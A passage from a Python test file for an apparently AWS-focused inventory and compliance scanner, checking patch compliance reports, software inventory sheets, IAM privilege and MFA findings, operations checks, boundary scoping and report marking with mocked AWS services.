    assert {"Software Summary", "Software Inventory", "Patch Compliance"} <= set(inv.sheetnames)
    summ = [[c.value for c in r] for r in inv["Software Summary"].iter_rows()]
    openssl = next(r for r in summ if r[0] == "openssl")
    assert openssl[3] == 2  # on two instances
    assert all(c.data_type != "f" for row in inv["Software Inventory"].iter_rows() for c in row)
    ec2_hdr = [c.value for c in inv["EC2 Instances"][2]]
    col = ec2_hdr.index("InstalledSoftware")
    vals = {r[ec2_hdr.index("InstanceId")].value: r[col].value for r in inv["EC2 Instances"].iter_rows(min_row=3)}
    assert vals["i-aaa"] == "2 packages" and vals["i-ddd"].startswith("Not collected")
    summary_text = " ".join(str(c.value) for r in inv["Summary"].iter_rows() for c in r if c.value)
    assert "2 of 4 running instances inventoried" in summary_text
    assert "50% of scanned instances compliant; 2 critical non-compliant; 1 not managed" in summary_text
    meta = {r[0].value: r[1].value for r in inv["Summary"].iter_rows() if r[0].value}
    assert meta["Total resources"] == 4  # instances only - packages and patch rows are not resources

    # Patch Compliance lists EVERY instance, worst first, including the one without an SSM agent
    ws = inv["Patch Compliance"]
    hdr = [c.value for c in ws[2]]
    status = [(r[hdr.index("InstanceId")].value, r[hdr.index("PatchStatus")].value) for r in ws.iter_rows(min_row=3)]
    assert status == [("i-bbb", "Non-compliant"), ("i-aaa", "Compliant"), ("i-ccc", "Never scanned"),
                      ("i-ddd", "Not managed (no SSM agent)")]
    dash = {r[0]: r[1] for r in inv["Patch Dashboard"].iter_rows(values_only=True) if r and r[0]}
    assert dash["Compliant"] == 1 and dash["Non-compliant"] == 1 and dash["Not managed (no SSM agent)"] == 1
    rate = next(v for k, v in dash.items() if str(k).startswith("Compliance rate"))
    assert rate == "50% of 2 scanned" and dash["Critical patches non-compliant"] == 2     # no Patch Details
    assert (inv_csv / "Software Summary.csv").exists() and (inv_csv / "Patch Compliance.csv").exists()

    findings, _ = run_ops_checks(res)
    got = {(f.check, f.resource, f.severity) for f in findings if f.category == "Patching"}
    assert ("Missing critical or security patches", "i-bbb", "High") in got
    assert ("Failed patch installs", "i-bbb", "High") in got
    assert ("Never scanned by Patch Manager", "i-ccc", "High") in got
    assert ("Running instance not managed by Systems Manager", "i-ddd", "High") in got
    assert not any(r == "i-aaa" for _, r, _ in got)


def test_instance_links_to_its_software(tmp_path):
    import datetime as dt
    from cloudsitrep.output import write_all
    from cloudsitrep.registry import select as sel
    from cloudsitrep.runner import ScanResult
    sw, pc = _software_and_patch_rows()
    ec2 = [{"Account": "123456789012", "Region": REGION, "InstanceId": i, "Name": n, "State": "running"}
           for i, n in (("i-aaa", "web1"), ("i-bbb", "db1"), ("i-ccc", "app1"))]
    res = ScanResult("123456789012", "aws", "arn:aws:iam::123456789012:user/jdoe", [REGION],
                     started=dt.datetime.now(dt.timezone.utc), finished=dt.datetime.now(dt.timezone.utc),
                     rows={"ec2_instances": ec2, "software_inventory": sw},
                     collectors=sel(["ec2_instances", "software_inventory"]))
    wb = load_workbook(write_all(res, tmp_path, ["xlsx"], "TestSystem")[0])
    ec2_ws, sw_ws = wb["EC2 Instances"], wb["Software Inventory"]
    hdr = [c.value for c in ec2_ws[2]]
    sw_hdr = [c.value for c in sw_ws[2]]
    for r in range(3, ec2_ws.max_row + 1):
        iid = ec2_ws.cell(row=r, column=hdr.index("InstanceId") + 1).value
        cell = ec2_ws.cell(row=r, column=hdr.index("InstalledSoftware") + 1)
        if iid == "i-ccc":                      # no software -> no link
            assert cell.hyperlink is None
            continue
        target = int(cell.hyperlink.location.split("!A")[1])
        assert sw_ws.cell(row=target, column=sw_hdr.index("InstanceId") + 1).value == iid
        # the block is contiguous and the first row links back to the instance
        block = [sw_ws.cell(row=x, column=sw_hdr.index("InstanceId") + 1).value
                 for x in range(target, target + int(cell.value.split()[0]))]
        assert set(block) == {iid}
        back = sw_ws.cell(row=target, column=sw_hdr.index("InstanceId") + 1).hyperlink.location
        assert back == f"'EC2 Instances'!A{r}"


def test_patch_details_and_links(tmp_path):
    import datetime as dt
    from cloudsitrep.collectors.software import patch_details
    from cloudsitrep.registry import select as sel
    from cloudsitrep.runner import ScanResult
    t0 = dt.datetime(2026, 12, 1, tzinfo=dt.timezone.utc)
    pt = lambda title, state, kb="KB1", cls="SecurityUpdates", sev="Important", cve="": {
        "Title": title, "KBId": kb, "Classification": cls, "Severity": sev, "State": state,
        "InstalledTime": t0, "CVEIds": cve}
    ctx = _stubbed_ctx({
        "ssm": [("describe_instance_information", {"InstanceInformationList": [
                    {"InstanceId": "i-aaa"}, {"InstanceId": "i-bbb"}]}),
                ("describe_instance_patches", {"Patches": [
                    pt("openssl-3.0.7-25", "INSTALLED"), pt("kernel-5.14.0-427", "NOT_APPLICABLE"),
                    pt("curl-8.5.0-2", "MISSING", cve="CVE-2026-0001,CVE-2026-0002")]}),
                ("describe_instance_patches", {"Patches": [pt("KB5034439", "FAILED", kb="KB5034439")]})],
        "ec2": [EC2_NAMES]})
    rows = [{"Account": "123456789012", "Region": REGION, **r} for r in patch_details(ctx)]
    aaa = [r for r in rows if r["InstanceId"] == "i-aaa"]
    assert [r["State"] for r in aaa] == ["Missing", "Installed"]       # needs-attention first; N/A dropped
    assert aaa[0]["CVEs"].startswith("CVE-2026-0001") and aaa[0]["InstanceName"] == "web1"

    compliance = [{"Account": "123456789012", "Region": REGION, "InstanceId": i, "InstanceName": n,
                   "PatchStatus": s, "MissingCount": m, "FailedCount": f}
                  for i, n, s, m, f in (("i-aaa", "web1", "Non-compliant", 1, 0), ("i-bbb", "db1", "Non-compliant", 0, 1),
                                        ("i-ccc", "app1", "Never scanned", None, None))]
    res = ScanResult("123456789012", "aws", "arn:aws:iam::123456789012:user/jdoe", [REGION],
                     started=dt.datetime.now(dt.timezone.utc), finished=dt.datetime.now(dt.timezone.utc),
                     rows={"patch_compliance": compliance, "patch_details": rows},
                     collectors=sel(["patch_compliance", "patch_details"]))
    from cloudsitrep.output import write_all
    wb = load_workbook(write_all(res, tmp_path, ["xlsx"], "TestSystem")[0])
    pc, pd = wb["Patch Compliance"], wb["Patch Details"]
    hdr, dhdr = [c.value for c in pc[2]], [c.value for c in pd[2]]
    for r in range(3, pc.max_row + 1):
        iid = pc.cell(row=r, column=hdr.index("InstanceId") + 1).value
        cell = pc.cell(row=r, column=hdr.index("PatchDetails") + 1)
        if iid == "i-ccc":
            assert cell.hyperlink is None and not cell.value
            continue
        target = int(cell.hyperlink.location.split("!A")[1])
        assert pd.cell(row=target, column=dhdr.index("InstanceId") + 1).value == iid
        assert pd.cell(row=target, column=dhdr.index("InstanceId") + 1).hyperlink.location == f"'Patch Compliance'!A{r}"
    mp = [r for r in wb["Missing Patches"].iter_rows(min_row=3, values_only=True)]
    hdr = [c.value for c in wb["Missing Patches"][2]]
    titles = {r[hdr.index("Title")]: dict(zip(hdr, r)) for r in mp}
    assert set(titles) == {"curl-8.5.0-2", "KB5034439"}           # missing + failed, never installed ones
    assert titles["curl-8.5.0-2"]["Instances"] == 1 and titles["curl-8.5.0-2"]["InstanceNames"] == "web1"
    assert titles["KB5034439"]["Failed"] == 1


def test_paginate_follows_nexttoken_without_sdk_paginator():
    from cloudsitrep.util import paginate

    class C:
        calls = []

        def can_paginate(self, op):
            return False

        def list_things(self, **kw):
            self.calls.append(kw.get("NextToken"))
            pages = {None: ({"Items": [1, 2], "NextToken": "a"}), "a": {"Items": [3], "NextToken": "b"},
                     "b": {"Items": [4]}}
            return pages[kw.get("NextToken")]

    c = C()
    assert list(paginate(c, "list_things", "Items", Foo=1)) == [1, 2, 3, 4]
    assert c.calls == [None, "a", "b"]


def test_software_and_patch_sheets_grouped_by_instance(tmp_path):
    import datetime as dt
    from cloudsitrep.output import write_all
    from cloudsitrep.registry import select as sel
    from cloudsitrep.runner import ScanResult
    sw, pc = _software_and_patch_rows()
    ec2 = [{"Account": "123456789012", "Region": REGION, "InstanceId": i, "Name": n, "State": "running"}
           for i, n in (("i-aaa", "web1"), ("i-bbb", "db1"))]
    res = ScanResult("123456789012", "aws", "arn:aws:iam::123456789012:user/jdoe", [REGION],
                     started=dt.datetime.now(dt.timezone.utc), finished=dt.datetime.now(dt.timezone.utc),
                     rows={"ec2_instances": ec2, "software_inventory": sw},
                     collectors=sel(["ec2_instances", "software_inventory"]))
    wb = load_workbook(write_all(res, tmp_path, ["xlsx"], "Example")[0])
    names = wb.sheetnames
    assert names.index("Software Inventory") == names.index("EC2 Instances") + 1
    ws = wb["Software Inventory"]
    assert ws.sheet_properties.outlinePr.summaryBelow is False
    hdr = [c.value for c in ws[2]]
    sw_col, id_col = hdr.index("Software") + 1, hdr.index("InstanceId") + 1
    headers = {}
    for r in range(3, ws.max_row + 1):
        v = ws.cell(row=r, column=sw_col).value
        if ws.cell(row=r, column=sw_col).font.bold:
            headers[ws.cell(row=r, column=id_col).value] = (r, v)
            assert ws.row_dimensions[r].outlineLevel in (0, None) and ws.row_dimensions[r].collapsed
        else:
            assert ws.row_dimensions[r].outlineLevel == 1 and ws.row_dimensions[r].hidden
    # db1 sorts before web1; each header names the instance and its package count
    assert headers["i-bbb"][1] == "db1 (i-bbb) - 2 packages"
    assert headers["i-aaa"][1] == "web1 (i-aaa) - 2 packages"
    assert headers["i-bbb"][0] < headers["i-aaa"][0]
    # the EC2 link lands on the instance's header row, which stays visible when collapsed
    e = wb["EC2 Instances"]
    eh = [c.value for c in e[2]]
    for r in range(3, e.max_row + 1):
        iid = e.cell(row=r, column=eh.index("InstanceId") + 1).value
        loc = e.cell(row=r, column=eh.index("InstalledSoftware") + 1).hyperlink.location
        assert loc == f"'Software Inventory'!A{headers[iid][0]}"


def _deny(monkeypatch, *operations):
    """Make the given API operations fail with AccessDenied (on top of moto)."""
    from botocore.client import BaseClient
    from botocore.exceptions import ClientError
    current = BaseClient._make_api_call

    def call(self, operation, params):
        if operation in operations:
            raise ClientError({"Error": {"Code": "AccessDenied", "Message": f"denied {operation}"}}, operation)
        return current(self, operation, params)
    monkeypatch.setattr(BaseClient, "_make_api_call", call)




@mock_aws
def test_classic_elb_failure_keeps_v2_rows(monkeypatch):
    ec2 = boto3.client("ec2", region_name=REGION)
    vpc = ec2.create_vpc(CidrBlock="10.0.0.0/16")["Vpc"]["VpcId"]
    subs = [ec2.create_subnet(VpcId=vpc, CidrBlock=f"10.0.{i}.0/24", AvailabilityZone=f"{REGION}{z}")["Subnet"]["SubnetId"]
            for i, z in ((1, "a"), (2, "b"))]
    elbv2 = boto3.client("elbv2", region_name=REGION)
    lb = elbv2.create_load_balancer(Name="web", Subnets=subs, Scheme="internet-facing")["LoadBalancers"][0]
    elbv2.create_listener(LoadBalancerArn=lb["LoadBalancerArn"], Protocol="HTTP", Port=80, DefaultActions=[
        {"Type": "redirect", "RedirectConfig": {"Protocol": "HTTPS", "Port": "443", "StatusCode": "HTTP_301"}}])
    elbv2.create_listener(LoadBalancerArn=lb["LoadBalancerArn"], Protocol="HTTP", Port=8080, DefaultActions=[
        {"Type": "fixed-response", "FixedResponseConfig": {"StatusCode": "200"}}])
    from cloudsitrep.collectors.network import load_balancers
    from cloudsitrep.session import RegionContext
    aws = AwsContext()
    # classic ELB denied: v2 rows survive, the failure is recorded
    from botocore.client import BaseClient
    from botocore.exceptions import ClientError
    current = BaseClient._make_api_call

    def call(self, operation, params):
        if operation == "DescribeLoadBalancers" and self.meta.service_model.api_version == "2012-06-01":  # classic
            raise ClientError({"Error": {"Code": "AccessDenied", "Message": "denied"}}, operation)
        return current(self, operation, params)
    monkeypatch.setattr(BaseClient, "_make_api_call", call)
    ctx = RegionContext(aws, REGION)
    rows = load_balancers(ctx)
    assert [r["Name"] for r in rows] == ["web"]
    assert rows[0]["HTTPWithoutRedirect"] == "8080"          # port 80 redirects to HTTPS -> not flagged
    assert ctx.problems and "Classic ELB" in ctx.problems[0]["Message"]




@mock_aws
def test_exit_codes(monkeypatch, tmp_path):
    assert main(["scan", "-r", REGION, "-s", "vpcs", "-o", str(tmp_path / "a"), "-q"]) == 0
    _deny(monkeypatch, "DescribeFlowLogs")
    assert main(["scan", "-r", REGION, "-s", "vpcs", "-o", str(tmp_path / "b"), "-q"]) == 4   # nothing collected
    assert main(["scan", "-r", REGION, "-s", "vpcs,subnets", "-o", str(tmp_path / "c"), "-q"]) == 3  # partial


@mock_aws
def test_scan_timeout_reports_unfinished_tasks():
    import time as _t
    from cloudsitrep.registry import Collector
    slow = Collector("slow", "Slow", "core", "ec2", lambda ctx: _t.sleep(3) or [])
    res = run_scan(AwsContext(), [slow], [REGION], quiet=True, timeout_minutes=1 / 60)
    assert any(e["Code"] == "Timeout" and e["Severity"] == "error" for e in res.errors)


def test_support_status_from_dated_table(tmp_path, monkeypatch):
    import datetime as dt
    from cloudsitrep.osinfo import load_support_table, support_status
    day = dt.date(2026, 12, 14)
    assert support_status("Amazon Linux 2", day) == "End of support (2026-06-30)"
    assert support_status("Windows Server 2016", day) == "Support ends 2027-01-12"
    assert support_status("RHEL 7", day).startswith("End of maintenance (ELS available until 2028-06-30)")
    assert support_status("RHEL 9", day) == ""                     # not listed -> no flag
    assert all(r["source"].startswith("https://") and r["checked"] for r in load_support_table())
    own = tmp_path / "eos.csv"
    own.write_text("os,support_ends,meaning,source,checked\nRHEL 9,2026-01-01,End of test,https://x,2026-12-14\n")
    assert support_status("RHEL 9", day, load_support_table(str(own))) == "End of test (2026-01-01)"


def _res(rows):
    from datetime import datetime, timezone
    from cloudsitrep.runner import ScanResult
    return ScanResult(account="123456789012", partition="aws", arn="arn:aws:iam::123456789012:user/jdoe",
                      regions=[REGION], started=datetime.now(timezone.utc), rows=rows)


def test_privileged_users_detected_and_flagged():
    from cloudsitrep.collectors.iam import _privilege
    admin_doc = {"Statement": [{"Effect": "Allow", "Action": "*", "Resource": "*"}]}
    details = {
        "Policies": [{"Arn": "arn:aws:iam::1:policy/Custom", "PolicyVersionList": [
            {"IsDefaultVersion": True, "Document": {"Statement": [{"Effect": "Allow", "NotAction": "iam:*", "Resource": "*"}]}}]}],
        "GroupDetailList": [{"GroupName": "ops", "AttachedManagedPolicies": [
            {"PolicyName": "AdministratorAccess", "PolicyArn": "arn:aws:iam::aws:policy/AdministratorAccess"}]}],
        "UserDetailList": [
            {"UserName": "viaGroup", "GroupList": ["ops"]},
            {"UserName": "inline", "UserPolicyList": [{"PolicyName": "god", "PolicyDocument": admin_doc}]},
            {"UserName": "custom", "AttachedManagedPolicies": [{"PolicyName": "Custom", "PolicyArn": "arn:aws:iam::1:policy/Custom"}]},
            {"UserName": "reader", "AttachedManagedPolicies": [
                {"PolicyName": "ReadOnlyAccess", "PolicyArn": "arn:aws:iam::aws:policy/ReadOnlyAccess"}]},
        ]}
    p = _privilege(details)
    assert p["viaGroup"] == "AdministratorAccess via group ops"
    assert p["inline"] == "god (inline)" and p["custom"] == "Custom" and p["reader"] == ""
    users = [{"UserName": "admin", "Privileged": True, "PrivilegedVia": "AdministratorAccess",
              "ConsoleAccess": True, "MFAEnabled": False},
             {"UserName": "dev", "Privileged": False, "ConsoleAccess": True, "MFAEnabled": False}]
    from cloudsitrep.opschecks import run_ops_checks
    from cloudsitrep.registry import load_all
    res = _res({"iam_users": users})
    res.collectors = [load_all()["iam_users"]]
    findings, _ = run_ops_checks(res)
    sev = {f.resource: (f.severity, f.detail) for f in findings if f.check == "IAM user with console access and no MFA"}
    assert sev == {"admin": ("High", "Administrator without MFA"), "dev": ("Medium", "Console password without MFA")}




def test_dedupe_key_keeps_only_the_home_region_row_synthetic_collector():
    """The runner's dedupe helper only: no registered collector sets a dedupe key (CloudTrail is read as a
    per-region status)."""
    from cloudsitrep.registry import Collector
    from cloudsitrep.runner import run_scan as rs

    def trails(ctx):
        return [{"TrailARN": "arn:t/org", "HomeRegion": "us-west-2", "Name": "org"}]
    col = Collector("cloudtrail_trails", "CloudTrail", "security", "cloudtrail", trails, dedupe="TrailARN")

    class Aws:
        account, partition, arn, fips, home_region = "1", "aws", "arn:aws:iam::1:user/x", False, "us-east-1"
        def service_regions(self, service): return []
        def client(self, *a, **k): return None
    res = rs(Aws(), [col], ["us-east-1", "us-west-2", "us-east-2"], quiet=True)
    assert [r["Region"] for r in res.rows["cloudtrail_trails"]] == ["us-west-2"]


@mock_aws
def test_boundary_file_scopes_scan_and_refuses_other_accounts(tmp_path, capsys):
    from cloudsitrep.cli import read_boundary
    b = tmp_path / "boundary.txt"
    b.write_text("# system X boundary\naccount: 999999999999\nus-east-1   # primary\n")
    assert read_boundary(b) == (["us-east-1"], ["999999999999"])
    assert main(["scan", "--boundary", str(b), "-s", "vpcs", "-o", str(tmp_path), "-q"]) == 2
    assert "not in the boundary file" in capsys.readouterr().err
    b.write_text("123456789012\nus-east-1\n")              # moto's account
    assert main(["scan", "--boundary", str(b), "-r", "us-west-2", "-s", "vpcs", "-o", str(tmp_path), "-q"]) == 2
    assert "outside the boundary" in capsys.readouterr().err
    assert main(["scan", "--boundary", str(b), "-s", "vpcs", "-o", str(tmp_path), "-q", "--no-zip"]) == 0
    xlsx = capsys.readouterr().out.strip().splitlines()[0]
    meta = {r[0]: r[1] for r in load_workbook(xlsx)["Summary"].iter_rows(values_only=True) if r and r[0]}
    assert meta["Scope"] == "Authorization boundary file boundary.txt (1 region)"
    assert meta["API endpoints"] == "Standard (non-FIPS)"


def test_fips_setting(monkeypatch):
    from cloudsitrep.cli import fips_setting
    monkeypatch.delenv("CLOUDSITREP_FIPS", raising=False)
    assert fips_setting(None) is None and fips_setting(False) is False
    monkeypatch.setenv("CLOUDSITREP_FIPS", "on")
    assert fips_setting(None) is True and fips_setting(False) is False   # flag wins
    monkeypatch.setenv("CLOUDSITREP_FIPS", "off")
    assert fips_setting(None) is False
    monkeypatch.setenv("CLOUDSITREP_FIPS", "maybe")
    with pytest.raises(ValueError):
        fips_setting(None)


@mock_aws
def test_ops_collectors_and_operations_checks(tmp_path):
    from cloudsitrep.opschecks import run_ops_checks
    ec2 = boto3.client("ec2", region_name=REGION)
    ec2.create_volume(AvailabilityZone=f"{REGION}a", Size=20, VolumeType="gp2")      # unattached + gp2
    ec2.allocate_address(Domain="vpc")                                                # idle EIP
    vpc = ec2.create_vpc(CidrBlock="10.9.0.0/16")["Vpc"]["VpcId"]
    sub = ec2.create_subnet(VpcId=vpc, CidrBlock="10.9.1.0/24")["Subnet"]["SubnetId"]
    eip = ec2.allocate_address(Domain="vpc")["AllocationId"]
    ec2.create_nat_gateway(SubnetId=sub, AllocationId=eip)
    boto3.client("dynamodb", region_name=REGION).create_table(
        TableName="orders", KeySchema=[{"AttributeName": "id", "KeyType": "HASH"}],
        AttributeDefinitions=[{"AttributeName": "id", "AttributeType": "S"}], BillingMode="PAY_PER_REQUEST")
    boto3.client("sqs", region_name=REGION).create_queue(QueueName="jobs")
    boto3.client("secretsmanager", region_name=REGION).create_secret(Name="db/app", SecretString="never-read")
    boto3.client("ecr", region_name=REGION).create_repository(repositoryName="web")
    boto3.client("sns", region_name=REGION).create_topic(Name="alerts")
    boto3.client("ecs", region_name=REGION).create_cluster(clusterName="apps")
    boto3.client("efs", region_name=REGION).create_file_system(CreationToken="share")
    cw = boto3.client("cloudwatch", region_name=REGION)
    cw.put_metric_alarm(AlarmName="cpu-high", MetricName="CPUUtilization", Namespace="AWS/EC2", Statistic="Average",
                        Period=300, EvaluationPeriods=1, Threshold=90, ComparisonOperator="GreaterThanThreshold")
    cw.set_alarm_state(AlarmName="cpu-high", StateValue="ALARM", StateReason="test")

    res = run_scan(AwsContext(), select(["ops", "ebs_volumes", "ec2_instances"]), [REGION], quiet=True)
    assert not [e for e in res.errors if e["Severity"] != "info"]
    R = res.rows
    assert len(R["nat_gateways"]) == 1 and len(R["elastic_ips"]) == 2 and R["ecs_clusters"][0]["ClusterName"] == "apps"
    assert R["dynamodb_tables"][0]["PointInTimeRecovery"] is False and R["dynamodb_tables"][0]["_arn"]
    assert R["secrets"][0]["Name"] == "db/app" and "never-read" not in str(R["secrets"])   # metadata only
    assert R["efs_filesystems"][0]["_arn"] and R["sns_topics"][0]["TopicName"] == "alerts"

    findings, checks = run_ops_checks(res)
    got = {(f.check, f.resource_type) for f in findings}
    for expected in [("Unattached EBS volume", "EBS Volume"), ("gp2 volume (gp3 is cheaper)", "EBS Volume"),
                     ("Elastic IP not attached", "Elastic IP"), ("DynamoDB point-in-time recovery off", "DynamoDB Table"),
                     ("Resource not protected by AWS Backup", "DynamoDB Table"),
                     ("Resource not protected by AWS Backup", "EFS File System"),
                     ("CloudWatch alarm in ALARM state", "CloudWatch Alarm"),
                     ("CloudWatch alarm with no actions", "CloudWatch Alarm"), ("Secret not rotated", "Secret"),
                     ("ECR repository without scan on push", "ECR Repository"),
                     ("SQS queue without a dead-letter queue", "SQS Queue")]:
        assert expected in got, expected
    # one EIP is used by the NAT gateway, the other is idle
    assert sum(f.check == "Elastic IP not attached" for f in findings) == 1
    # checks with no source collector in this scan are not listed at all
    assert not any(c.check.startswith("RDS") for c in checks)

    from cloudsitrep.output import write_all
    xlsx = write_all(res, tmp_path, ["xlsx", "csv", "json"], "Ops")
    wb = load_workbook(xlsx[0])
    assert wb.sheetnames[:3] == ["Briefing", "Summary", "Operations Checks"]
    sev = [r[0] for r in wb["Operations Checks"].iter_rows(min_row=5, values_only=True) if r[0] in ("High", "Medium", "Low")]
    assert sev == sorted(sev, key={"High": 0, "Medium": 1, "Low": 2}.get)
    assert (xlsx[1] / "Operations Checks.csv").exists()
    assert json.loads(xlsx[2].read_text())["operations_checks"]["findings"]


def test_ops_checks_partial_data_and_patching():
    import datetime as dt
    from cloudsitrep.opschecks import check_rows, run_ops_checks
    from cloudsitrep.registry import load_all
    cols = load_all()
    old_scan = (dt.datetime.now(dt.timezone.utc) - dt.timedelta(days=20)).isoformat()
    res = _res({
        "ec2_instances": [
            {"InstanceId": "i-1", "Region": REGION, "State": "running", "InstanceType": "m4.large",
             "OS": "RHEL 7", "OSSupport": "End of maintenance (2024-06-30)", "SSMAgent": "Online"},
            {"InstanceId": "i-2", "Region": REGION, "State": "stopped", "InstanceType": "t3.small",
             "StoppedSince": "2025-01-01", "SSMAgent": "Online"},
            {"InstanceId": "i-3", "Region": REGION, "State": "running", "InstanceType": "t3.small",
             "SSMAgent": "Not managed"}],
        "patch_compliance": [{"InstanceId": "i-1", "Region": REGION, "PatchStatus": "Non-compliant", "MissingCount": 3,
                              "FailedCount": 0, "CriticalMissing": 1, "SecurityMissing": 0,
                              "InstalledPendingReboot": 2, "LastOperation": "Scan", "LastOperationEnd": old_scan,
                              "SSMAgent": "Online", "AgentLatest": False, "AgentVersion": "3.1"}],
        "patch_schedules": [],
        "backup_protected_resources": [],
    })
    res.collectors = [cols[k] for k in ("ec2_instances", "patch_compliance", "patch_schedules",
                                        "backup_protected_resources")]
    res.errors = [{"Collector": "backup_protected_resources", "Region": REGION, "Severity": "error",
                   "Code": "AccessDenied", "Message": "denied"}]
    findings, checks = run_ops_checks(res)
    got = {(f.check, f.resource, f.severity) for f in findings}
    assert ("Operating system past or near end of support", "i-1", "High") in got
    assert ("Running instance not managed by Systems Manager", "i-3", "High") in got
    assert ("Missing critical or security patches", "i-1", "High") in got
    assert ("Patched but reboot pending", "i-1", "Medium") in got
    assert ("Patch scan older than 7 days", "i-1", "Medium") in got
    assert ("SSM agent out of date", "i-1", "Low") in got
    assert ("Region with managed instances but no patch schedule", REGION, "High") in got
    assert ("Previous-generation instance type", "i-1", "Low") in got
    assert ("Instance stopped more than 30 days", "i-2", "Low") in got
    assert findings[0].category == "Patching"           # patching leads among the High findings
    # Backup list unreadable: no false "not protected" findings, and the check says so
    assert not any(f.check == "Resource not protected by AWS Backup" for f in findings)
    status = {r["Check"]: r["Status"] for r in check_rows(checks)}
    assert status["Resource not protected by AWS Backup"].startswith("Partly checked - source data incomplete")

    # Patch Manager data unreadable in the region: instances are Unknown, never "not managed"
    from cloudsitrep.patching import status_rows
    res.rows["patch_compliance"] = []
    res.errors.append({"Collector": "patch_compliance", "Region": REGION, "Severity": "error",
                       "Code": "AccessDenied", "Message": "denied"})
    assert {r["PatchStatus"] for r in status_rows(res) if r["State"] == "running"} == {"Unknown (patch data unreadable)"}
    findings, _ = run_ops_checks(res)
    assert not any(f.check == "Running instance not managed by Systems Manager" for f in findings)


def test_patch_baselines_and_schedules():
    from cloudsitrep.collectors.software import patch_baselines, patch_schedules
    aws_default = "arn:aws:ssm:us-east-1:123456789012:patchbaseline/pb-0aaaaaaaaaaaaaaaa"
    ctx = _stubbed_ctx({"ssm": [
        ("describe_patch_groups", {"Mappings": [{"PatchGroup": "prod", "BaselineIdentity": {"BaselineId": "pb-0123456789abcdef0"}}]}),
        ("describe_patch_baselines", {"BaselineIdentities": [
            {"BaselineId": aws_default, "BaselineName": "AWS-RedHatDefaultPatchBaseline", "OperatingSystem": "REDHAT_ENTERPRISE_LINUX", "DefaultBaseline": True},
            {"BaselineId": "arn:aws:ssm:us-east-1:123456789012:patchbaseline/pb-0bbbbbbbbbbbbbbbb", "BaselineName": "AWS-SuseDefault", "OperatingSystem": "SUSE", "DefaultBaseline": False},
            {"BaselineId": "pb-0123456789abcdef0", "BaselineName": "prod-rhel", "OperatingSystem": "REDHAT_ENTERPRISE_LINUX", "DefaultBaseline": False}]}),
        ("get_patch_baseline", {"BaselineId": aws_default, "ApprovalRules": {"PatchRules": [
            {"PatchFilterGroup": {"PatchFilters": [{"Key": "CLASSIFICATION", "Values": ["Security"]}]}, "ApproveAfterDays": 7}]}}),
        ("get_patch_baseline", {"BaselineId": "pb-0123456789abcdef0", "ApprovedPatches": ["KB1"], "ApprovalRules": {"PatchRules": []}}),
    ]})
    rows = {r["BaselineName"]: r for r in patch_baselines(ctx)}
    assert set(rows) == {"AWS-RedHatDefaultPatchBaseline", "prod-rhel"}          # unused AWS baseline skipped
    assert rows["prod-rhel"]["PatchGroups"] == "prod" and rows["prod-rhel"]["Owner"] == "Custom"
    assert rows["AWS-RedHatDefaultPatchBaseline"]["ApprovalRules"] == "CLASSIFICATION=Security -> approve after 7 days"
    assert rows["AWS-RedHatDefaultPatchBaseline"]["_rules"] == [
        {"text": "CLASSIFICATION=Security -> approve after 7 days", "days": 7, "until": ""}]
    assert rows["prod-rhel"]["_readable"] and rows["prod-rhel"]["_rules"] == []

    ctx = _stubbed_ctx({"ssm": [
        ("describe_maintenance_windows", {"WindowIdentities": [
            {"WindowId": "mw-0123456789abcdef0", "Name": "sunday-patch", "Enabled": True, "Schedule": "cron(0 3 ? * SUN *)", "Duration": 3}]}),
        ("describe_maintenance_window_tasks", {"Tasks": [{"WindowTaskId": "00000000-0000-0000-0000-000000000001", "TaskArn": "AWS-RunPatchBaseline"}]}),
        ("describe_maintenance_window_targets", {"Targets": [{"Targets": [{"Key": "tag:Patch", "Values": ["yes"]}]}]}),
        ("get_maintenance_window_task", {"TaskInvocationParameters": {"RunCommand": {"Parameters": {"Operation": ["Install"]}}}}),
        ("list_associations", {"Associations": [
            {"AssociationId": "00000000-0000-0000-0000-0000000000a1", "Name": "AWS-RunPatchBaseline", "ScheduleExpression": "rate(1 day)",
             "Targets": [{"Key": "InstanceIds", "Values": ["*"]}], "Overview": {"Status": "Success"}},
            {"AssociationId": "00000000-0000-0000-0000-0000000000a2", "Name": "AWS-GatherSoftwareInventory"}]}),
        ("describe_association", {"AssociationDescription": {"Parameters": {"Operation": ["Scan"]}}}),
    ]})
    sched = patch_schedules(ctx)
    assert [(r["Type"], r["Operation"], r["Targets"]) for r in sched] == [
        ("Maintenance window", "Install", "tag:Patch=yes"), ("State Manager association", "Scan", "InstanceIds=*")]


def test_old_cloudcensus_settings_still_apply(monkeypatch):
    import cloudsitrep
    monkeypatch.setenv("CLOUDCENSUS_FIPS", "on")
    monkeypatch.setenv("CLOUDSITREP_FIPS", "x")             # registers it so the test restores it
    monkeypatch.delenv("CLOUDSITREP_FIPS")
    cloudsitrep._legacy_env()
    from cloudsitrep.cli import fips_setting
    assert fips_setting(None) is True
    monkeypatch.setenv("CLOUDSITREP_FIPS", "off")          # the new name wins
    cloudsitrep._legacy_env()
    assert fips_setting(None) is False


def test_marking_neutral_default_cui_opt_in(monkeypatch):
    from cloudsitrep.marking import MarkingRequired, handling_note, resolve
    monkeypatch.delenv("CLOUDSITREP_MARKING", raising=False)
    monkeypatch.delenv("CLOUDSITREP_ORGANIZATION", raising=False)
    assert resolve("aws", organization="Acme Corp\n") == "FOR INTERNAL USE ONLY"   # no organization on it
    # GovCloud is unclassified only (FedRAMP High / IL5): CUI by default, never renamed
    assert resolve("aws-us-gov", organization="Acme Corp") == "CUI"
    assert resolve("aws-us-gov") == "CUI"
    assert resolve("aws-us-gov", "cui", organization="Acme Corp") == "CUI"
    assert resolve("aws", "CUI") == "CUI"                                     # a federal system in commercial
    assert resolve("aws", "proprietary", organization="Acme") == "PROPRIETARY"  # --marking still wins
    assert handling_note("ACME CORP CONFIDENTIAL").startswith("Internal use only")
    assert resolve("aws") == "FOR INTERNAL USE ONLY" and resolve("aws-cn") == "COMPANY CONFIDENTIAL"
    assert handling_note("FOR INTERNAL USE ONLY").startswith("For internal use only")
    from cloudsitrep.marking import cui_hint
    assert "CUI by default" in cui_hint("aws-us-gov", "PROPRIETARY") and not cui_hint("aws-us-gov", "CUI")
    assert "CUI by default" in cui_hint("aws-us-gov", "") and not cui_hint("aws", "FOR INTERNAL USE ONLY")
    assert resolve("aws", "proprietary") == "PROPRIETARY" and resolve("aws-us-gov", "none") == ""
    with pytest.raises(MarkingRequired):
        resolve("aws-iso")                                     # classified partitions: operator must say
    assert resolve("aws-iso", "SECRET//NOFORN") == "SECRET//NOFORN"


def test_marked_report_everywhere(tmp_path):
    import datetime as dt
    from cloudsitrep.output import write_all
    from cloudsitrep.registry import select as sel
